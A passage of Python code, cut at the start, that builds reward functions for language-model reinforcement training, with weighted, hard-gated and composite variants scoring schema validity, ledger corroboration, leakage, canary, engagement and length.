                        weights=w,
                        simulator=sim,
                        hard_gate=False,
                    )
                )
        return breakdowns

    if single_composite:

        def reward_composite(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [b.total for b in _score_batch(prompts, completions, **kwargs)]

        return [reward_composite]

    if hard_gate:

        def reward_schema(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [
                round(hw.w_base_validity, 6) if b.gate_passed else 0.0
                for b in _score_batch(prompts, completions, **kwargs)
            ]

        def reward_ledger(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [
                round(hw.w_corroboration * b.r_corroboration, 6) if b.gate_passed else 0.0
                for b in _score_batch(prompts, completions, **kwargs)
            ]

        def reward_noleak(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [0.0 for _ in _score_batch(prompts, completions, **kwargs)]

        def reward_canary(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [
                round(hw.w_canary * b.r_canary, 6) if b.gate_passed else 0.0
                for b in _score_batch(prompts, completions, **kwargs)
            ]

        def reward_engage(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [
                round(hw.w_engage * b.r_engage, 6) if b.gate_passed else 0.0
                for b in _score_batch(prompts, completions, **kwargs)
            ]

        def reward_length_penalty(
            prompts: Sequence[Any],
            completions: Sequence[Any],
            **kwargs: Any,
        ) -> list[float]:
            return [
                round(-b.length_penalty, 6) if b.gate_passed else 0.0
                for b in _score_batch(prompts, completions, **kwargs)
            ]

        return [
            reward_schema,
            reward_ledger,
            reward_noleak,
            reward_canary,
            reward_engage,
            reward_length_penalty,
        ]

    def reward_schema(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [
            round(w.w_schema * b.r_schema, 6) for b in _score_batch(prompts, completions, **kwargs)
        ]

    def reward_ledger(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [
            round(w.w_ledger * b.r_ledger, 6) for b in _score_batch(prompts, completions, **kwargs)
        ]

    def reward_noleak(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [round(b.r_noleak, 6) for b in _score_batch(prompts, completions, **kwargs)]

    def reward_canary(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [
            round(w.w_canary * b.r_canary, 6) for b in _score_batch(prompts, completions, **kwargs)
        ]

    def reward_engage(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [
            round(w.w_engage * b.r_engage, 6) for b in _score_batch(prompts, completions, **kwargs)
        ]

    def reward_length_penalty(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[float]:
        return [round(-b.length_penalty, 6) for b in _score_batch(prompts, completions, **kwargs)]

    return [
        reward_schema,
        reward_ledger,
        reward_noleak,
        reward_canary,
        reward_engage,
        reward_length_penalty,
    ]
